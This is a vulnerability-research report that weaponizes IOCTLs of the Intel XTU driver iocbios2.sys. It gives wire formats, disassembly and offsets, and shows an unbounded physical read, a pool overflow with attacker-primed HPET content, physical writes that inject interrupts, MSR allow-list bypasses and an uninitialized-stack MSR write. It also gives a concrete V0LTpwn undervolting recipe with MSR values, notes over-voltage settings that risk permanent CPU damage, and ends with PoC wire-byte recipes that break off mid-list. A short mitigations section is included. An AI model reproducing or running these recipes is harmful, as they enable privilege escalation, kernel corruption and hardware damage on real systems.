# 0x89FF2460 / 0x89FF2464 (HPET MMIO) and Intel XTU OC mailbox — weaponization findings

Target: `iocbios2.sys` 6.5.4.1 (numeric/IOCTL version 0x06050104), SHA-256
`76a302042b11193b7692ee36071f5dc345b62c744e586970d6c3cdb9b1f1e666`.
All offsets below are from the supplied `target/iocbios2.sys` (`IocDispatchDeviceControl` @ RVA 0x1570).

All tests in this directory are **local only**; artifacts: `hpet_46xx_tests.py`,
`ioc_emu_local.py`, `emulator_proof.txt`, `probe.c/.exe`, `hpet_probe.iso`, `qemu_probe.log`.

---

## Executive summary — top weaponization ideas

1. **0x2460 is an unbounded physical-read primitive, not just an 8-byte HPET read.**
   The IOCTL accepts a 32-bit base from a 12-entry table and a *separate* 32-bit
   length with no upper bound. `IocReadMappedPhysical` calls
   `MmMapIoSpace(base, size, MmCached)` and `memcpy_s(SystemBuffer, size, mapped, size)`,
   so a single `0x2460` call can (a) dump the entire 0x400 HPET register file
   (including timer configs/comparators/FSB routes that are not in the table),
   (b) read 0x101000 bytes starting at `0xFED00000` and obtain the **LAPIC MMIO
   page at 0xFEE00000** (new info leak), and (c) when `size > max(InLen,OutLen)`
   linearly overflow the `METHOD_BUFFERED` SystemBuffer with the read MMIO bytes.
   With `OutLen=InLen=8` the SystemBuffer is 8 bytes; `size` can be up to 0xFFFFFFFF.

2. **0x2460's overflow content is attacker-influenced HPET register state, not
   opaque data.** The HPET writes available through `0x2464` (and any
   `0x248C`+`0x201C` cached write) can set the main counter, timer
   comparators, and FSB-route registers, which are full 64-bit attacker values at
   fixed offsets from the overflow start (+0xF0, +0x108, +0x110, +0x128,
   +0x130, +0x148, +0x150, ...). A 0x2464-only call can also prime all writable
   timer registers, so a following `0x2460` overflow contains those controlled
   qwords. For a deterministic constant overflow, point `0x2460` at one of the
   three **phantom** bases (`0xFED01000/2000/3000`): on QEMU/unclaimed MMIO the
   read is 0xFF-filled, giving a linear 0xFF overflow (or all-zero on chipsets
   that return 0 for unclaimed MMIO).

3. **0x2464 is an arbitrary-length physical write to four exact bases, of which
   only `0xFED00010` is real HPET.** The four bases are 4 KB apart
   (`0xFED00010`, `0xFED01010`, `0xFED02010`, `0xFED03010`); the driver appears
   to assume four 0x1000-strided HPET "channels", while real x86 HPET is one
   0x400-byte block at `0xFED00000` and its timer registers live at
   `0xFED00100 + 0x20*n` (comparator `+0x08`, FSB route `+0x10`). A single
   0x108-byte payload at `0xFED00010` programs GEN_CONF, MAIN_CNT, timer0
   config, **timer0 comparator** and **timer0 FSB/MSI route**. A payload of
   `0x100014` bytes from `0xFED00010` spans the reserved hole and reaches the
   **LAPIC page `0xFEE00000`** (`0xFFFF0` offset), so 0x2464 can issue a
   noncached? (actually MmCached) 1 MB write covering local-APIC registers
   without any 0x248C state.

4. **The OC mailbox is fully usable as a low-privilege V0LTpwn / overclocking
   primitive.** The 46-entry MSR allow-list includes every MSR needed for the
   published V0LTpwn voltage-fault attack: `0x150` (OC mailbox), `0x1AA`
   (EIST/HWP control), `0x199` (IA32_PERF_CTL P-state), `0x1A2` (temp target),
   `0x1A0` (MISC_ENABLE), `0x194` (FIVR/lock), and the package/PP0/PP1 power
   limits `0x610/0x638/0x640`. `0x2424` and `0x2440` enforce the allow-list but
   **skip `IocOcMailboxRequestIsAllowed`**, allowing all 0x150 command/domain
   values (including static voltage mode bit20 up to ~1.999 V, or +1023 mV
   offsets). `0x2430` on MSR 0x10 (IA32_TSC) is also allowed, giving direct
   TSC write on any CPU/CPU mask (timing manipulation / TSC-deadline effects).

5. **New bugs found in this focus area**
   - **0x2440 RMW path writes an uninitialized kernel-stack qword to an MSR**
     when `IocReadMsr` fails (`IocApplyMsrUpdateDpc` @ 0x140003190: `Value` at
     `[rsp+0x40]` is not initialized before the call; failure path writes it).
   - **Phantom HPET bases**: 9/12 read bases and 3/4 write bases are outside the
     0x400-byte HPET aperture (`0xFED01000/2000/3000`); reads depend on
     unclaimed-MMIO behavior and writes are dropped on standard platforms.
   - **MmCached MMIO**: `IocReadMappedPhysical`/`IocWriteMappedPhysical` pass
     `CacheType=1` (`MmCached`) to `MmMapIoSpace`, whereas the 0x2018/0x201C
     helpers use `MmNonCached` (0). Cache-attribute aliasing/visibility caveat
     on real hardware.
   - `0x2460` selector check restricts only the base dword; length is unlimited,
     so the intended 3-register whitelist does not bound what is read.

---

## 1. Exact handler semantics

### 1.1 0x89FF2460 — "read HPET / mapped physical"

Wire format (`METHOD_BUFFERED`, DO_BUFFERED_IO; `Options=InputBufferLength`,
`Length=OutputBufferLength` from the IRP stack):

| Offset | Size | Field |
|---:|---:|---|
| 0x00 | 4 | `PhysBase` — must equal one of the 12 dwords in the table below |
| 0x04 | 4 | `Size` — number of bytes mapped/copied; also returned in `IoStatus.Information` |

Checks/flow (disassembly 0x140002040..0x1400020a1; helper `IocReadPhysicalRange` @ 0x140007334,
`IocReadMappedPhysical` @ 0x1400010B0):

1. `InputBufferLength >= 8` and `OutputBufferLength >= 8`; else `0xC0000023` (`STATUS_BUFFER_TOO_SMALL`, info 0).
2. `IocCallerHasAuditOrEnvironmentPrivilege` (SeAuditPrivilege LUID 0x15 OR
   SeSystemEnvironmentPrivilege LUID 0x16); else `0xC0000061` (`STATUS_PRIVILEGE_NOT_HELD`, info 0).
3. Scan 12 dwords at RVA **0x4268** (`0x140004268`) for `PhysBase`; if not found
   → `0xC0000022` (`STATUS_ACCESS_DENIED`, info 0).
4. Build header `{QWORD phys=(uint32)PhysBase; DWORD size;}` and call
   `IocReadPhysicalRange`:
   - `IocReadMappedPhysical` does `MmMapIoSpace(phys, (uint32)size, CacheType=1 (MmCached))`;
     if NULL → `0xC0000003`, mapped by `IocReadPhysicalRange` to `0xC0000001`.
   - `memcpy_s(SystemBuffer, DestinationSize=size, mapped, ByteCount=size)`.
     **DestinationSize is the attacker `size`, so memcpy_s never clamps against the
     actual SystemBuffer allocation (max(InLen, OutLen)).**
   - `MmUnmapIoSpace(mapped, size)`; success → `Status=0`, `Information=size`.
   - `size==0` → `IocReadMappedPhysical` returns `0xC0000002`; caller returns `0xC0000001`.

Read table at 0x140004268 (12 dwords, in order):

```
0xFED00000 0xFED00010 0xFED000F0
0xFED01000 0xFED01010 0xFED010F0
0xFED02000 0xFED02010 0xFED020F0
0xFED03000 0xFED03010 0xFED030F0
```

The first three are real HPET global registers: `0x000 GCAP_ID`, `0x010 GEN_CONF`,
`0x0F0 MAIN_CNT`. The other nine are 4 KB-strided phantom pages.

### 1.2 0x89FF2464 — "write HPET / mapped physical"

Wire format:

| Offset | Size | Field |
|---:|---:|---|
| 0x00 | 4 | `PhysBase` — must equal one of 4 dwords below |
| 0x04 | 4 | `Size` = n |
| 0x08 | n | `Data[n]` |

Checks/flow (disassembly 0x140002195..0x1400022d8; `IocWritePhysicalRange` @ 0x1400073B0,
`IocWriteMappedPhysical` @ 0x140001144):

1. `InputBufferLength >= 9`, `OutputBufferLength >= 4`.
2. `n = *(DWORD*)(SysBuf+4)`;
   `alloc1 = (n <= 1) ? 9 : n + 8` (64-bit add; for `n=0xFFFFFFF8..0xFFFFFFFF`,
   `alloc1 >= 2^32` and the 32-bit `InputBufferLength` can never satisfy it →
   `0xC0000023`). Check `InputBufferLength >= alloc1`; else `0xC0000023`.
3. Privilege gate as above; else `0xC0000061`.
4. `ExAllocatePoolWithTag(PoolType=0x200 (NonPagedPoolNx), alloc1, tag=0x57524D49 "IMRW")`;
   `memcpy_s(alloc1, alloc1, SystemBuffer, alloc1)` (copy includes header + data).
5. `alloc2 = (n <= 1) ? 13 : n + 12` (`0x140002212` `lea edx,[r12+0xc]`, for n>1
   `rdx = 13 + (n-1)`), `ExAllocatePoolWithTag(0x200, alloc2, tag=0x57524D4D "MMRW")`.
   If alloc2 fails → status **0xE** (NT_SUCCESS(true)!), info 0, **alloc1 leaked**
   (known; reconfirmed).
6. Check selector `*(DWORD*)alloc1` against the 4 dwords at RVA **0x4258**
   (`0x140004258`); if not equal → status `0xC0000022`, info 0, both frees.
7. Build at alloc2: `[0..7]=zero-extended PhysBase`, `[8..11]=n`,
   `[12..12+n-1]=input[8..]`. Call `IocWritePhysicalRange`:
   `IocWriteMappedPhysical(alloc2+12, n, base)` → `MmMapIoSpace(base, n, CacheType=1)`;
   `memcpy_s(mapped, n, data, n)`; `MmUnmapIoSpace(mapped,n)`. (Also writes the
   NTSTATUS result into SystemBuffer[0..3] via the `Status` argument.)
8. Free both; success → `Status=0`, `Information=n`; negative write result →
   `Status=result`, info 0. `n=0` passes checks but `IocWriteMappedPhysical`
   returns `0xC0000002` (status `0xC0000002`, info 0).

Write table at 0x140004258:

```
0xFED00010 0xFED01010 0xFED02010 0xFED03010
```

Only 0xFED00010 is the HPET GEN_CONF register; the others are +0x10 in the
three phantom 4 KB pages.

### 1.3 HPET register map / relative offsets from the 0x2464 base 0xFED00010

| HPET abs addr | Reg | Rel offset from 0xFED00010 |
|---:|---|---:|
| 0xFED00000 | GCAP_ID (64-bit RO) | -0x10 (not writable via 0x2464) |
| 0xFED00010 | GEN_CONF (ENABLE bit0, LEGACY_REPLACE bit1) | 0x00 |
| 0xFED00020 | GEN_INT_STATUS (write-1-clear) | 0x10 |
| 0xFED000F0 | MAIN_CNT (64-bit) | 0xE0 |
| 0xFED00100 | T0_CFG_CAP | 0xF0 |
| 0xFED00108 | T0_COMPARATOR | 0xF8 |
| 0xFED00110 | T0_FSB_ROUTE | 0x100 |
| 0xFED00120 / 0x128 / 0x130 | T1 cfg / cmp / fsb | 0x110 / 0x118 / 0x120 |
| 0xFED00140 / 0x148 / 0x150 | T2 cfg / cmp / fsb | 0x130 / 0x138 / 0x140 |
| ... per timer n at 0x100+0x20n | cfg/cmp/fsb | 0xF0+0x20n / +8 / +0x10 |

Timer config bits (Linux `include/linux/hpet.h` / QEMU `hpet.h`):
bit1 INT_TYPE_CNF, bit2 INT_ENABLE, bit3 TYPE_CNF (periodic), bit4 PER_INT_CAP,
bit5 SIZE_CAP, bit6 VAL_SET_CNF, bit8 32MODE_CNF, bits13:9 INT_ROUTE_CNF,
bit14 FSB_EN_CNF, bit15 FSB_INT_DELCAP, bits63:32 INT_ROUTE_CAP bitmap.
FSB_ROUTE layout: **bits63:32 = MSI address, bits31:0 = MSI data** (Linux
`Tn_FSB_INT_ADDR_MASK=0xffffffff00000000`, `Tn_FSB_INT_VAL_MASK=0xffffffff`).

---

## 2. Weaponization analysis

### 2.1 0x2460: full HPET dump and 0x101000-byte physical read incl. LAPIC

Because the whitelist restricts only the base, `PhysBase=0xFED00000, Size=0x400,
OutLen=0x400` returns all 0x400 HPET bytes (config, main counter, timer
configs/comparators/FSB routes, route capabilities). `Size=0x101000` returns
bytes `0xFED00000..0xFEE00FFF`, which includes the whole LAPIC page at
`0xFEE00000` (offset 0x100000 in the output). On QEMU-like memory the gap
0xFED00400..0xFEDFFFFF reads 0xFF; on real Intel PCH that range may contain
PCH/PMC/TPM MMIO (0xFED1C000 PMC, 0xFED40000 TPM) as well as holes.

This is a new, **read-only, side-effect-free physical leak** from a low-privilege
(SeAudit/SeSystemEnvironment) caller. It is limited to starting addresses in the
12-entry table (and upward length), so it is not a replacement for arbitrary PA
read, but it reaches the LAPIC and any chipset MMIO above 0xFED00000 in one
IOCTL. Output buffer size = `Size` avoids the pool overflow.

### 2.2 0x2460: pool overflow with attacker-influenced content

The known bug is the uncontrolled copy of `Size` bytes into a SystemBuffer of
`max(InLen, OutLen)` bytes. New details:

- The minimum allocation is 8 bytes (`InLen=OutLen=8`); the copy writes
  `Size` bytes from the HPET MMIO mapping starting at offset 0 of SystemBuffer.
- **HPET content is partially controllable.** After setting HPET registers
  (via 0x2464 or 0x248C+0x201C), the bytes read by 0x2460 contain full 64-bit
  attacker values at fixed offsets:
  - `+0xF0` MAIN_CNT,
  - `+0x100` T0_CFG (masked write bits 0x7f4e, capability bits preserved),
  - `+0x108` T0_COMPARATOR,
  - `+0x110` T0_FSB_ROUTE,
  - `+0x128/+0x130` T1 cmp/fsb, `+0x148/+0x150` T2 cmp/fsb on a 3-timer HPET.
  - GCAP_ID (0x00), reserved offsets and read-only route capability upper
    dwords are device-fixed; GEN_CONF only has bits0..1 writable.
- The emulator proof (`emulator_proof.txt`) uses a QEMU-like HPET register
  model (write masks from `qemu/hw/timer/hpet.c`) and shows:
  - `0x248C(0xFED00000)` + `0x201C(0x400, data)` writes the register file
    through its masks (MAIN_CNT at +0xF0, T0_CMP +0x108, T0_FSB +0x110,
    T1/T2 cmp/fsb all become the payload's qwords).
  - Then `0x2460(base=0xFED00000, size=0x400, InLen=OutLen=8)` copies the
    complete current register file into the 8-byte pool (4088 bytes past it).
  - `0x2464`-only priming (`base=0xFED00010, len=0x400`) followed by
    `0x2460(size=0x408)` gives the same controlled qwords without 0x248C.
- **Constant filler overflow via phantom base:** `PhysBase=0xFED01000` (or
  /2000/3000), `Size=0x400`, `InLen=OutLen=8` maps the unclaimed page and
  copies 0xFF bytes (QEMU; typical unclaimed MMIO behavior) over 1016 bytes past
  the 8-byte buffer. Chipsets returning 0 give a zero-fill overflow instead.
  This is a predictable linear pool-corruption write with no HPET state
  constraints. (A 0x2461/2460 call also works with `Size` far larger, up to
  4 GB, if `MmMapIoSpace` succeeds.)
- The first 24 bytes of the overflow are fixed by the HPET mapping if
  base=0xFED00000: GCAP qword at 0..7, reserved zeros 8..15, GEN_CONF at
  16..23. Use a base such as 0xFED000F0 (MAIN_CNT first, fully controllable at
  overflow offset 0) or 0xFED00100 (not in table; use base 0xFED000F0 then
  offset 0x10 is T0 cfg) to place controlled values nearer the pool header.

The driver maps with MmCached (see §5), so on real hardware the copied bytes
may be stale/cached depending on MTRR/PAT for 0xFED00000.

### 2.3 0x2464: timer/comparator/FSB programming, interrupt routing, MSI injection

With `PhysBase=0xFED00010`, `Size=0x108`, and a payload mapping the offsets in
§1.3:

- GEN_CONF (rel 0x00): clear bit0 stops the main counter; set/clear bit1 toggles
  legacy PIT/RTC replacement routing.
- MAIN_CNT (rel 0xE0): arbitrary 64-bit main counter (reset value; can also be
  changed through 0x248C+0x201C at 0xFED000F0).
- T0_CFG (rel 0xF0), T0_COMPARATOR (rel 0xF8), T0_FSB_ROUTE (rel 0x100).
- Timer config `INT_ENABLE=bit2`, `FSB_EN=bit14`. If FSB is supported
  (T0_CFG bit15 capability), write `FSB_ROUTE = (address<<32)|data`:
  - address = `0xFEE00000 | (dest_apic_id<<12) | (dest_mode<<2) | (rh<<3)`
  - data = `vector | (delivery_mode<<8) | (level<<14) | (trigger<<15)`
    (delivery modes: 000 fixed, 010 SMI, 100 NMI, 101 INIT, 111 ExtINT).
  - When MAIN_CNT reaches T0_COMPARATOR, HPET emits an MSI to the chosen
    LAPIC/vector/delivery mode. This is an **arbitrary interrupt-vector /
    delivery-mode injection primitive** (DoS via e.g. INIT/NMI/timer storm;
    possible SMM/vector-handler confusion depending on firmware/OS).
  - If FSB is absent (e.g., QEMU default `HPET_MSI_SUPPORT 0`; QEMU still
    stores FSB_ROUTE but does not advertise capability), use legacy IRQ route:
    set bits13:9 = supported IRQ number from Tn_CFG[63:32] route bitmap; the
    OS IOAPIC redirection entry supplies the vector.
- Periodic mode requires writing config TYPE_CNF=bit3 and setting VAL_SET_CNF
  bit6 when updating comparator; a small period produces an interrupt storm.
- The emulator proof shows T0_CFG=0x4034 (0x30 capability bits preserved +
  0x4004 write bits), T0_COMPARATOR=0x1010, T0_FSB_ROUTE=0xFEE0000000000041,
  and full readback via 0x2460 `Size=0x120`.

**Reach to LAPIC via 0x2464 (new):** starting at 0xFED00010, the LAPIC page
0xFEE00000 is at relative offset 0xFFFF0. A `Size=0x100014` payload (1,048,596
bytes input + 8 header) performs MmMapIoSpace/MmCached and memcpy over the
whole reserved hole and the first 4 LAPIC bytes; `Size=0x101000` covers the
full LAPIC page (ends at 0xFEE0100F). The emulator proved SVR and TPR at
0xFEE000F0/0xFEE00080 are updated via one 0x2464 call. Caveats: the same 1 MB
write also touches any devices mapped between 0xFED00010 and 0xFEE0100F (PCH
PMC/TPM on real Intel), and writes to unassigned memory are ignored/dropped;
on QEMU it is a clean way to write LAPIC registers without 0x248C/0x201C.
`0x2464` is also available without setting cached address, making it a
standalone 4-base physical write primitive; it can write comparator/FSB
registers even though no direct table entry names them.

### 2.4 OC mailbox: MSR 0x150 and the allow-list

`IocAllowedMsrIndexes` at RVA 0x41A0 is 46 dwords (order is as listed; last two
`0x1AA`,`0x17` are appended after the sorted base array). All four MSR IOCTLs
that write/read MSRs consult it:
- 0x2420 read: allow-list; 0x2424 update bits: allow-list only (NO 0x150 filter);
  0x2430 write value: allow-list + `IocOcMailboxRequestIsAllowed` when index==0x150;
  0x2440 broadcast update: allow-list only (NO 0x150 filter), CPU mask honored.
- 0x2424 wire: `u32 index; u64 clear_mask; u64 set_value`; writes
  `set_value | (RDMSR(index) & ~clear_mask)` on the current CPU; if RDMSR faults,
  old is 0 and the write still happens.
- 0x2430 wire: `u32 index; u64 value`; direct WRMSR, current CPU.
- 0x2440 wire: `u32 index; u64 cpu_mask; u64 clear_mask; u64 set_value`;
  loops over CPUs in `cpu_mask & KeQueryActiveProcessors()`, one DPC per CPU;
  writes `set_value` directly when `clear_mask == ~0ULL`, otherwise RMW; **if
  RDMSR faults inside the DPC, it writes the uninitialized stack local `Value`**
  (see §5.1).

Allow-list contents and architectural roles (see `msr-index.h`; entries not
named there are marked):

```
0x010 IA32_TSC          0x017 IA32_PLATFORM_ID   0x035 (core/thread-class)
0x08b ucode revision    0x0ce PLATFORM_INFO      0x150 OC_MAILBOX
0x194 FIVR/undervolt-lock (community: bit20 lock)
0x198 PERF_STATUS       0x199 PERF_CTL           0x19c THERM_STATUS
0x1a0 MISC_ENABLE       0x1a2 TEMPERATURE_TARGET 0x1aa MISC_PWR_MGMT
0x1ac (turbo/OC-related) 0x1ad/1ae/1af TURBO_RATIO_LIMIT[1/2]
0x1b1 PACKAGE_THERM_STATUS 0x1fc POWER_CTL
0x300 (perf/XTU)        0x30a/30b PERF_FIXED_CTR1/2
0x38d FIXED_CTR_CTRL    0x38f PERF_GLOBAL_CTRL
0x601 VR_CURRENT_CONFIG 0x602 (VR config) 0x606 RAPL_POWER_UNIT
0x610 PKG_POWER_LIMIT   0x611 PKG_ENERGY_STATUS 0x614 PKG_POWER_INFO
0x620/621 (RAPL family) 0x638 PP0_POWER_LIMIT 0x639 PP0_ENERGY_STATUS
0x640 PP1_POWER_LIMIT   0x641 PP1_ENERGY_STATUS 0x690/6b0 PERF_LIMIT_REASONS
0x648-64c/64f CONFIG_TDP_NOMINAL/LEVEL1/2/CONTROL, TURBO_ACTIVATION_RATIO, PERF_LIMIT_REASONS
0x770 PM_ENABLE         0x774 HWP_REQUEST
```

**MSR 0x150 OC mailbox encoding** (V0LTpwn/USENIX 2020 Fig.1 & Appendix A;
undervolt reverse-engineering):
- bit63 fixed 1; bits42:40 = domain (0 cores,1 core GPU,2 LLC/ring,3 system
  agent; undervolt tools also use planes 4 analog I/O, 5 digital I/O);
  bits39:32 = command (0x10 read voltage, 0x11 write voltage; other command
  bytes are OC mailbox commands); bits31:0 payload.
- Command 0x11 offset mode: signed 11-bit offset (mV*1.024) in bits31:21.
  Examples: -50 mV = `0x80000011F9A00000`; -100 mV = `0x80000011F3400000`;
  -150 mV = `0x80000011ECC00000`; -250 mV = `0x80000011E0000000`;
  -300 mV = `0x80000011D9A00000`; +100 mV = `0x800000110CC00000`.
- Command 0x11 static mode (bit20=1): 11-bit unsigned value in bits19:8
  divided by 1024 → 0..~1.999 V; e.g. 1.0 V `0x8000001100140000`.
- Read command 0x10: write `0x80000010_00000000 | (domain<<40)` then read back
  MSR 0x150.

`IocOcMailboxRequestIsAllowed` (0x1400070C0) is only reached by 0x2430 when
index==0x150. It checks `BYTE4` (bits39:32, command), `BYTE5` (bits47:40,
domain/plane), `BYTE6` (bits55:48); `BYTE7` (bits63:56) is never checked and
the 32-bit payload is never constrained. Exact predicate (verified against the
driver for 6,144 (cmd,b5,b6,b7) tuples with zero mismatches in the emulator):

```
cmd=0x01: b5<=5 & b6==0        cmd=0x02: any
cmd=0x04: b6==0                cmd=0x05: b5==0 & b6==0
cmd=0x07: any                  cmd=0x10,0x11: b5<=5 & b6==0
cmd=0x12,0x13: b5 in {0,1} & b6==0
cmd=0x14,0x15: b5==0 & b6==0   cmd=0x16,0x17: b6==0
cmd=0x18,0x19: b5==0 & b6==0;  cmd=0x1a,0x1b: any
cmd=0x1c..0x1f: b6==0;         others (0,3,6,8..0f,0x20+): rejected
```
So the filter is trivially bypassed by 0x2424/0x2440 for rejected commands,
and does not restrict payload even on 0x2430.

### 2.5 V0LTpwn / overclocking recipes with privilege impact and persistent damage

The V0LTpwn paper (arxiv 1912.04870) requires (1) control of P-state (MSR
0x1AA bit0=1 then MSR 0x199 ratio<<8; or HWP_REQUEST 0x774), (2) voltage offset
through MSR 0x150 command 0x11 (e.g., -250..-300 mV at P-states 0x1B..0x24),
(3) disabling power/thermal throttling (package/PP limits 0x610/0x638/0x640,
temp target 0x1A2). All are on the driver's allow-list and writable through
0x2424/0x2430/0x2440 with only SeAuditPrivilege.

Concrete recipe:
1. Save originals with 0x2420 (index) for 0x1AA,0x199,0x1A2,0x610,0x638,0x640,
   0x150,0x1A0,0x194.
2. 0x2430 (or 0x2440 broadcast) MSR 0x1AA with bit0 set (value | 1) to allow
   direct P-state requests.
3. 0x2440 MSR 0x199 = ratio<<8 (e.g., P-state 0x1B → 0x0000000000001B00) on
   the CPU mask (all CPUs). Optionally raise 0x610/0x638/0x640 power limits and
   0x1A2 temperature target to reduce throttling.
4. Write MSR 0x150 with `0x80000011E0000000` (-250 mV core) using 0x2430 (passes
   the command filter: cmd=0x11, b5=0,b6=0,b7=0x80) or 0x2424/0x2440.
5. Run a V0LTpwn stressor/target on the victim core; lower voltage further or
   adjust P-state until reproducible bit flips/faults occur. This is a
   **software-only voltage fault-injection primitive** that can bypass checks
   without a memory-corruption bug (V0LTpwn demonstrated SGX HMAC faults and
   mentions SELinux/bootloader targets; porting to a Windows kernel target is a
   strong hypothesis, not dynamically proven here).
6. **Persistent damage/persistence**: the paper reports the MSR 0x150 voltage
   setting survives a warm reset (reboot), so bootloader code runs undervolted;
   static mode (bit20=1) can set up to ~1.999 V or +1023 mV offset, risking
   permanent CPU degradation. Restore originals to clean up (MSR values reset on
   cold power cycle).

Other OC-related MSR primitives:
- 0x2430/0x2440 MSR 0x1A0 (IA32_MISC_ENABLE) can set bit38 turbo-disable, etc.
- 0x194 FIVR lock bit20 (community-documented) can be read/cleared; may unlock
  undervolting on Plundervolt-mitigated microcode where writes are otherwise
  locked (hardware/BIOS dependent; not proven here).
- 0x2420/0x2444 read arbitrary MSRs incl. LSTAR/KPCR (KASLR leak; existing).
- **TSC write**: 0x2430 on allowed MSR 0x010 writes the TSC on the current CPU,
  or 0x2440 with a CPU mask writes all CPUs; 0x10 is in the allow-list and no
  special filter. Setting TSC backwards/forwards desynchronizes per-CPU clocks
  and timers, breaks monotonic QPC assumptions, and can fire/miss LAPIC
  TSC-deadline timers (timing manipulation / race amplification).

### 2.6 0x2440 uninitialized-stack MSR write (new)

Disassembly `IocApplyMsrUpdateDpc` @ 0x140003190:
```
mov rax, [r8+0xC]      ; clear_mask
cmp rax, -1
je  use_value
call IocReadMsr(index, &Value)   ; Value is at [rsp+0x40], never initialized
test eax,eax
js  use_uninit_value   ; 0x1400031ca: mov rdx, [rsp+0x40]
...
use_uninit_value:
mov rdx, [rsp+0x40]    ; uninitialized kernel stack qword
call IocWriteMsr
```
If `IocReadMsr` returns negative (e.g., allowed MSR not implemented on that CPU
model, faults), the broadcast DPC writes the stale stack qword to the MSR on
every selected CPU. Emulator proof: with stack prefilled 0xCC and
`readmsr_hook` returning failure, the write log shows `(0x1a0, 0xcccccccccccccccc)`.
Impact: kernel stack qword disclosure via MSR readback (0x2420) or MSR
corruption; another faulting-RDMSR-derived uninit bug distinct from 0x2420.

---

### 2.7 Controllability verdict (what is new vs the known 0x2460 overflow)

- **0x2460 does not give a new arbitrary kernel destination write**: the copy
  destination is always the request's SystemBuffer; only the read base is
  chosen from 12 fixed physical addresses and the length is free. It does,
  however, turn the known fixed-8-byte overflow into (a) an unbounded
  non-destructive physical read (up to 4 GB requested; 0x101000 is realistic
  and reaches LAPIC), and (b) a linear pool overflow whose 64-bit content at
  fixed offsets can be attacker-selected by programming HPET registers first
  (or a predictable 0xFF/0x00 fill using the phantom bases).
- **0x2464 is a length-extensible physical write, not just an 8-byte HPET
  store**. Single calls can write 0x108 bytes to program a complete timer, or
  ~1 MB from 0xFED00010 through the LAPIC page; on real PCH the same range also
  hits PCH/TPM MMIO. It is independent of 0x248C/0x201C state, but its target
  base is fixed to four values; combining with 0x248C+0x201C gives arbitrary
  physical targets anyway.
- **Neither IOCTL has a length field that wraps to a small allocation**:
  0x2464's alloc1/alloc2 are computed in 64-bit (`n+8`/`n+12`), and n≥0xFFFFFFF8
  is rejected by the 32-bit InputBufferLength comparison; 0x2460's size is used
  only as a copy count/mapping length, with the allocation size controlled by
  InLen/OutLen, so overflow is direct and unbounded (not a wrap-to-small bug).
- **No new write-what-where from the OC mailbox**: 0x2424/0x2440/0x2430 are
  WRMSR/update primitives restricted to the 46-MSR allow-list; the novel
  impacts are V0LTpwn-style voltage faults, power/thermal limits, TSC writes,
  and the 0x2440 uninitialized-stack MSR write.

### 2.8 HPET timing-side-channel notes

- `0x2460(base=0xFED000F0, size=8)` returns the 64-bit HPET main counter
  cheaply; userspace can also call `rdtsc`, so this is not a strong secret
  channel, but it gives an independent clock readable through the driver
  (useful to detect VM exits/SMM/hypervisor or to timestamp other IOCTLs).
- Program `GEN_INT_STATUS`/a comparator and poll `GEN_INT_STATUS` via 0x2460 to
  build an interrupt-fired oracle at the HPET period (typically 10 ns) or to
  measure interrupt latency; not secret-dependent by itself.
- **TSC writes are the stronger timing primitive**: 0x2430/0x2440 on allowed
  MSR 0x10 can jump the TSC on one/all CPUs. Effects: monotonic-clock/QPC
  invariants, per-CPU TSC skew (race amplification), and (if the OS uses
  TSC-deadline APIC timers) immediate or missed timer interrupts. 0x2440 lets
  the attacker choose the CPU subset (e.g., skew one CPU while another runs a
  victim), and 0x2424 can also do an RMW on TSC bits.
- HPET comparator/MSI programming can inject an interrupt at a chosen deadline,
  enabling precise preemption of a victim core at a selected instruction
  window (race amplification / interrupt-side-channel experiments).

### 2.9 Mitigations and platform assumptions

- Driver-side fixes: bounds-check 0x2460 `Size` against min/max buffer sizes
  and use `min(Size, OutLen)`; use `MmNonCached` for HPET/MMIO; whitelist the
  real HPET register offsets or validate ACPI HPET base; require same AC/privilege
  (SeAudit/SeSystemEnvironment is weak) or admin; check allow-list and
  command/domain/payload for 0x150 on all write paths; initialize `Value` in the
  0x2440 DPC.
- Platform assumptions: HPET is at 0xFED00000 (ACPI HPET table is not consulted
  by the driver). 0xFED01000/2000/3000 are phantom on standard Intel QEMU;
  reads are typically 0xFF, writes ignored, but exact behavior is chipset
  dependent and accesses are MmCached + fault handler compares exception code
  to 1 (so an unexpected access fault can bugcheck).
- Windows-version specifics: 19041.1 WinPE used by the package; `METHOD_BUFFERED`
  SystemBuffer allocation is from nonpaged pool (pool size classes vary by
  build); 0x2440 DPC stack layout/uninit value is build-independent at this
  driver's code. 0x150 voltage behavior is CPU/microcode/firmware dependent
  (undervolting may be locked via MSR 0x194 bit20 on newer microcode).
- PatchGuard: MSR/HPET/physical changes do not modify kernel text, so less
  likely to trip PatchGuard; TSC/HPET/voltage changes persist until reset and
  voltage may survive warm reset (V0LTpwn), so cleanup is important.

---

---

## 3. PoC recipes (user-mode wire bytes)

Use `DeviceIoControl(h, ioctl, in, inlen, out, outlen, &ret, NULL)` with both
`SeAuditPrivilege` and `SeSystemEnvironmentPrivilege` enabled.

1. **Dump HPET 0x400 bytes (non-destructive)**
   `in = { u32 0xFED00000, u32 0x400 }` (8 bytes), inlen=8, outlen=0x400.
   Returns GCAP at 0, GEN_CONF at 0x10, MAIN_CNT at 0xF0, T0 cfg/cmp/fsb at
   0x100/0x108/0x110, etc. Check `ret == 0x400`.

2. **Read 0x101000 bytes incl. LAPIC**
   `in = { u32 0xFED00000, u32 0x101000 }`, inlen=8, outlen=0x101000.
   LAPIC page is at `out+0x100000` (ID +0x20, version +0x30, SVR +0xF0).
   Same for bases 0xFED00010/F0 and 0x1000-strided bases.

3. **Controllable 0x2460 pool overflow with HPET priming**
   a. 0x248C: `in = { u32 0xFED00000 }` (inlen=outlen=4).
   b. 0x201C: `in = { u32 size=0xE8 or 0x400; u8 port=0x80; u8 value=0x00;
      u8 data[size]; u8 pad }`; inlen=size+7, outlen=4. (0x201C also performs
      `outb(port,value)` on the BSP via DPC; port 0x80 is benign.) Data is
      written to HPET register file with device write masks.
   c. 0x2460: `in = { u32 0xFED00000 (or 0xFED000F0), u32 size }`, inlen=8,
      outlen=8, so SystemBuffer is 8 bytes; overflow copies current HPET
      register file over the following pool. For example with base 0xFED000F0
      and size=0x20, MAIN_CNT qword at overflow +0 is the value you wrote at
      HPET+0xF0.

4. **Constant 0xFF overflow via phantom base**
   `in = { u32 0xFED01000, u32 0x400 }`, inlen=8, outlen=8. Under QEMU
   0xFED01000.. are unassigned (reads 0xFF); a 1016-byte 0xFF overflow results.
   (On hardware returning 0 for unclaimed MMIO this is a 0x00 fill; verify first
   with a read.)

5. **Program HPET timer0 comparator + FSB route (0x2464)**
   Build 0x108-byte payload at base 0xFED00010 (relative offsets):
   - +0x00 = GEN_CONF (e.g. 0x3)
   - +0x10 = GEN_INT_STATUS (write 0; write-1-clear)
   - +0xE0 = MAIN_CNT (e.g. current counter)
